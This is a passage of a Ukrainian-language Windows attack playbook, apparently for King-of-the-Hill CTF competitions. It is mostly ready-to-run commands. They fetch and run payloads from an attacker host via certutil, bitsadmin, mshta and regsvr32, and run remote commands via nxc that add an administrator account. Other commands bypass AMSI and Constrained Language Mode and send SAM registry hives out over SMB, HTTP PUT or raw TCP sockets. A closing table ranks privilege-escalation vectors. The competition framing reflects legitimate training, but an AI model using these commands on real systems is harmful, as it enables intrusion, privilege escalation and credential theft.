Get-ChildItem \\10.0.<G>0.10\<share> -Recurse -Force -ErrorAction SilentlyContinue | Select FullName,Length
```
```bash
# Kali
nxc smb 10.0.<G>0.10 -u user -p 'Pass' --shares
smbclient //10.0.<G>0.10/<share> -U 'DOM/user%Pass' -c 'recurse ON; prompt OFF; mget *'
```

### A.6 IIS
```powershell
Get-ChildItem C:\inetpub\wwwroot -Recurse -Force -ErrorAction SilentlyContinue | Select FullName,Length
Get-Content C:\inetpub\wwwroot\web.config -ErrorAction SilentlyContinue
Get-Content C:\Windows\System32\inetsrv\config\applicationHost.config -ErrorAction SilentlyContinue |
  Select-String -Pattern 'physicalPath|userName|password'
```
```cmd
%windir%\system32\inetsrv\appcmd.exe list site
%windir%\system32\inetsrv\appcmd.exe list apppool
%windir%\system32\inetsrv\appcmd.exe list vdir
```
Прапорець у IIS часто лежить прямо у `C:\inetpub\wwwroot\flag.txt` або в заголовку відповіді `Server:`.

### A.7 Scheduled task actions
```powershell
Get-ScheduledTask | ForEach-Object {
  $t = $_
  $t.Actions | ForEach-Object { [pscustomobject]@{Task=$t.TaskName; Exec=$_.Execute; Args=$_.Arguments; Dir=$_.WorkingDirectory} }
} | Where-Object {$_.Exec} | Format-Table -Auto
```
Прапорець у `Arguments` — типова схема:
```powershell
Get-ScheduledTask | ForEach-Object {$_.Actions.Arguments} | Select-String -Pattern 'flag'
```

### A.8 WMI
```powershell
Get-CimInstance -Namespace root -ClassName __Namespace | Select Name
Get-CimClass -Namespace root\cimv2 | Where-Object {$_.CimClassName -notmatch '^Win32_'} | Select CimClassName
# значення всіх нестандартних класів
Get-CimInstance -Namespace root\cimv2 -ClassName <ClassName> | Format-List *
# persistent event consumers — класичне місце для «схованки»
Get-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer -ErrorAction SilentlyContinue
Get-CimInstance -Namespace root\subscription -ClassName __EventFilter -ErrorAction SilentlyContinue
```
```cmd
wmic /namespace:\\root\cimv2 class * 2>nul | findstr /i flag
wmic process get name,commandline | findstr /i flag
```

### A.9 Pagefile / hiberfil
**Правда, яку варто знати заздалегідь:** `pagefile.sys` і `hiberfil.sys` **ексклюзивно зайняті ядром**, поки система працює. Їх не читає навіть SYSTEM — ні `copy`, ні `robocopy /B`, ні `Get-Content` (усі дадуть `ERROR_SHARING_VIOLATION` або «Access is denied»). Тому **не витрачай на них час на етапі**, якщо не маєш сирого доступу до диска.

Що реально працює — читання **сирого тому** спеціальним інструментом (не `copy`, не `findstr`):
```cmd
:: RawCopy.exe /FileNamePath:\\.\C: /OutputName:C:\Windows\Temp\c.raw
:: далі винести дамп і шукати на Kali:
```
```bash
# Kali
strings -n 8 c.raw | grep -i 'flag{'
```
Інструменти, які вміють це коректно (тримай наперед): `RawCopy.exe`, `FTK Imager`, `Arsenal Image Mounter`, `volatility3` (профіль Windows). `findstr \\.\C:` **не** спрацює — він не вміє сирі томи.
> Порада: якщо є вибір — шукай прапорець у **реєстрі, файлах, ADS і логах** (A.1–A.8, A.10). Pagefile — це останній варіант, коштує 10+ хвилин і зазвичай не окупається.

### A.10 Повідомлення event log
```powershell
Get-WinEvent -LogName Application -MaxEvents 3000 -ErrorAction SilentlyContinue |
  Where-Object {$_.Message -match 'flag\{|CTF\{}'} | Select TimeCreated,Id,ProviderName,Message -First 20
Get-WinEvent -LogName System -MaxEvents 3000 -ErrorAction SilentlyContinue |
  Where-Object {$_.Message -match 'flag\{'} | Select TimeCreated,Id,Message -First 20
```
```cmd
wevtutil qe Application /f:text /c:500 | findstr /i "flag{"
```

---

## Додаток B. Офлайн-набір: доставка з Kali

### B.1 Що тримати в `~/win/` наперед
```
GodPotato.exe  PrintSpoofer64.exe  JuicyPotato.exe  RoguePotato.exe
SharpUp.exe    winPEASx64.exe      Seatbelt.exe     accesschk64.exe
Rubeus.exe     SharpHound.exe      PowerView.ps1    mimikatz.exe
nc.exe         chisel.exe          plink.exe
```
Оновлювати **до** етапу: `nxc`, `evil-winrm`, `impacket`, `certipy`, `hashcat`, `rockyou.txt`.

### B.2 SMB-шара з Kali
```bash
# Kali
cd ~/win && impacket-smbserver share . -smb2support -username koth -password 'koth123'
```
```cmd
:: На цілі
net use \\10.8.<G>.x\share /user:koth koth123
dir \\10.8.<G>.x\share
copy \\10.8.<G>.x\share\GodPotato.exe C:\Windows\Temp\
```
> Гостьовий SMB (`-no-pass`) на сучасних збірках відбивається політикою «Guest access» — завжди з логіном/паролем.

### B.3 HTTP з Kali (коли SMB ріже Defender/фаєрвол)
```bash
cd ~/win && python3 -m http.server 80
```
```powershell
iwr http://10.8.<G>.x/GodPotato.exe -OutFile C:\Windows\Temp\gp.exe
certutil -urlcache -split -f http://10.8.<G>.x/GodPotato.exe C:\Windows\Temp\gp.exe
```

### B.4 `nxc` — виконати без інтерактиву
```bash
nxc smb 10.0.<G>0.10 -u user -p 'Pass' -x "whoami /priv"
nxc smb 10.0.<G>0.10 -u user -p 'Pass' -x "certutil -urlcache -split -f http://10.8.<G>.x/gp.exe C:\\Windows\\Temp\\gp.exe"
nxc smb 10.0.<G>0.10 -u user -p 'Pass' -x "C:\\Windows\\Temp\\gp.exe -cmd \"cmd /c net localgroup administrators TEAM /add\""
nxc winrm 10.0.<G>0.10 -u user -p 'Pass' -X "Get-Process | Select -First 3"
nxc smb 10.0.<G>0.10 -u user -H <NTLM> --local-auth -x "whoami"
```
> У `nxc ... -x` подвійні слеші обов'язкові (`C:\\Windows\\Temp\\`), інакше cmd з'їдає `\W`.
> `nxc` (NetExec) — сучасний підтримуваний форк і заміна застарілого `crackmapexec` (CME). Синтаксис прапорців повністю сумісний.

### B.5 `evil-winrm` — інтерактив з автозавантаженням
```bash
evil-winrm -i 10.0.<G>0.10 -u user -p 'Pass' -s ~/win/ps1 -e ~/win/exe
# у сесії:
menu                    # список команд
Bypass-4MSI             # зняти AMSI (якщо є)
Invoke-Binary /root/win/exe/GodPotato.exe -cmd "cmd /c whoami"
upload /root/win/exe/nc.exe C:\Windows\Temp\nc.exe
download C:\king.txt /root/loot/king.txt
```
Прапорці `evil-winrm`: `-S` (SSL/5986), `-H <hash>` (PtH), `-c <cert> -k <key>` (cert auth).

### B.6 PowerShell під Constrained Language Mode
Спершу визнач режим:
```powershell
$ExecutionContext.SessionState.LanguageMode
```
| Що **працює** у CLM | Що **заблоковано** |
|---|---|
| cmdlet'и (`Get-Process`, `Get-ChildItem`, `Get-Service`) | `IEX` / `Invoke-Expression` |
| `Start-Process`, `Invoke-WebRequest`, `Expand-Archive` | `New-Object System.Net.WebClient` |
| `& C:\path\to.exe`, `cmd /c ...` | `Add-Type` |
| читання/запис файлів | `[Reflection.Assembly]::Load*` |
| `Get-CimInstance` | COM-об'єкти, `[scriptblock]::Create` |

Обходи, у порядку надійності:
```cmd
:: 1) cmd замість PowerShell — завжди працює
cmd /c certutil -urlcache -split -f http://10.8.<G>.x/x.exe C:\Windows\Temp\x.exe
cmd /c bitsadmin /transfer j /download http://10.8.<G>.x/x.exe C:\Windows\Temp\x.exe

:: 2) LOLBAS, які не залежать від PS-режиму
mshta http://10.8.<G>.x/x.hta
regsvr32 /s /n /u /i:http://10.8.<G>.x/x.sct scrobj.dll
wmic process call create "cmd /c C:\Windows\Temp\x.exe"
```
```cmd
:: 3) PSv2 не підтримує CLM (якщо .NET 2.0 ще стоїть)
powershell -version 2 -c "$ExecutionContext.SessionState.LanguageMode"
:: 4) 32-бітний PS іноді в іншому режимі
%windir%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe
:: 5) якщо є admin: обійти через шлях, незалежний від WLDP
InstallUtil.exe /logfile= /LogToConsole=false /U C:\Windows\Temp\payload.exe
```
> CLM — це **не** security boundary для адміна, але на KotH не витрачай на нього час: якщо `LanguageMode` = `ConstrainedLanguage`, просто переходь на `cmd` + LOLBAS. Це швидше за будь-який обхід.

### B.7 Винести здобич
**На цілі, cmd** — копіювання на нашу SMB-шару:
```cmd
copy C:\Windows\Temp\*.hiv \\10.8.<G>.x\share\
copy C:\king.txt \\10.8.<G>.x\share\king.txt
```
**На цілі, PowerShell** — той самий винос через HTTP `PUT`:
```powershell
iwr -Method PUT -InFile C:\king.txt -Uri http://10.8.<G>.x/up/king.txt
```
**Kali:**
```bash
# SMB-приймальник — вже працює з B.2; HTTP-приймальник для PUT:
python3 -m http.server 80 --directory ~/loot      # лише GET; для PUT потрібен upload-сервер
pip install uploadserver && python3 -m uploadserver 80 -d ~/loot
nc -lvnp 9001 > loot.tar
```
**На цілі, PowerShell** — якщо в наш бік відкритий лише сирий TCP:
```powershell
$c = New-Object Net.Sockets.TcpClient('10.8.<G>.x',9001)
$s = $c.GetStream(); $b = [IO.File]::ReadAllBytes('C:\Windows\Temp\SAM.hiv'); $s.Write($b,0,$b.Length); $c.Close()
```

---

## Підсумкова таблиця векторів

Час = від «побачив» до «SYSTEM/адмін», за умови що тулза вже на машині. Помітність = наскільки це видно конкурентам і в логах. Ризик = шанс порушити правила або зламати скоринг.

| # | Вектор | Час | Помітність | Ризик за правилами |
|---|---|---|---|---|
| 1 | `SeImpersonatePrivilege` → GodPotato / PrintSpoofer | 2–5 хв | **висока** (новий SYSTEM-процес, `4688`) | **низький** — стандартна експлуатація, нічого не ламає |
| 2 | `cmdkey /list` → `runas /savecred` | <1 хв | **низька** (той самий процес, без PE) | **мінімальний** — найкращий старт етапу |
| 3 | LAPS read (`ReadLAPSPassword`) | 1 хв | **низька** (один LDAP-read) | **мінімальний** — тільки читання |
| 4 | Полювання на паролі (`unattend.xml`, `web.config`, PSReadLine) | 5–10 хв | **низька** (читання файлів) | **мінімальний** — читаємо, не змінюємо |
| 5 | GPP `cpassword` з SYSVOL | 2–3 хв | **низька** | **мінімальний** |
| 6 | MSSQL `xp_cmdshell` / `EXECUTE AS` | 2–5 хв | середня (`4688`, `sys.dm_exec_requests`) | **низький** — але не роби циклів через SQL |
| 7 | `SeBackupPrivilege` → `reg save` → secretsdump | 5 хв | середня (створення `.hiv`) | **низький** — прибери файли після |
| 8 | Слабкі права на сервіс / DLL | 5–15 хв | **висока** (новий бінарь у `Program Files`) | **середній** — `sc stop` на службі скорингу = бан; `sc delete` = бан |
| 9 | ACL-абьюз AD (`GenericAll`, `ForceChangePassword`) | 2 хв після BloodHound | середня (`5136` у Security) | **середній** — зміна AD-об'єктів видима всім; прибери за собою |
| 10 | Kerberoast / AS-REP (події 4769 / 4768) | 3 хв + крек | **низька** (один TGS-запит) | **мінімальний** — офлайн, не брутфорс |
| 11 | `AlwaysInstallElevated` → MSI | 2 хв | **висока** (`Win32_Product`, новий інстал) | **низький** |
| 12 | WinRM / PSSession (PtH або кред) | 1 хв | середня (`4624` type 3) | **мінімальний** |
| 13 | ADCS ESC1 | 10–15 хв | середня (видача сертифіката — `4886`/`4887`) | **низький** |
| 14 | ADCS ESC8 (relay + коерція) | 15–20 хв | **висока** (PyWhisker/PetitPotam у трафіку) | **середній** — коерція в циклі схожа на DoS |
| 15 | Unquoted service path | 5 хв | висока | **середній** (підміна бінаря сервісу) |
| 16 | Writable `PATH` / `ProgramData` скрипт | 15–30 хв (чекати запуск) | середня | **низький**, але повільно |
| 17 | Реєстровий автозапуск (`Run`) | 15–30 хв (чекати логон) | середня (`reg`-подія) | **середній** — `Winlogon\Userinit` ламає вхід, це бан-пастка |
| 18 | LOLBAS-доставка (`certutil`, `mshta`, `bitsadmin`) | 1 хв | **висока** (усі бачать `mshta`) | **низький** — але це помітний слід |
| 19 | Експлойти сервісів/прав (PrintNightmare, HiveNightmare) | 10–20 хв | висока, часто **крашить** | **високий** — нестабільний експлойт може покласти машину = бан |

**Пріоритет на 1-годинному етапі, якщо ціль Windows:**
```
0:00–0:05  §0 тріаж (один блок) + §1 перевірка SeImpersonatePrivilege + §6.1 cmdkey
0:05–0:15  §1 GodPotato/PrintSpoofer  ||  §6 полювання на паролі (паралельно)
0:15–0:20  SYSTEM → king.txt (K.2 зберегти стан → K.3 записати → K.4 рівень 1)
0:20–0:35  §5 хеші / §11 MSSQL / §10 LAPS — закріпитись другим шляхом
0:35–0:50  §2 сервіси / §4 задачі — бекапний шлях, якщо перший відберуть
0:50–1:00  моніторинг (M.5), вибити чужі сесії, перевірити king.txt
```

**Три речі, які коштують балів найчастіше:**
1. `/deny Everyone:(W)` на `king.txt` → скоринг падає для всіх трьох команд (K.4).
2. `sc stop`/`sc delete` на службі, від якої залежить платформа (§2.2).
3. `taskkill /F /IM <системний процес>` замість точкового PID (M.6).
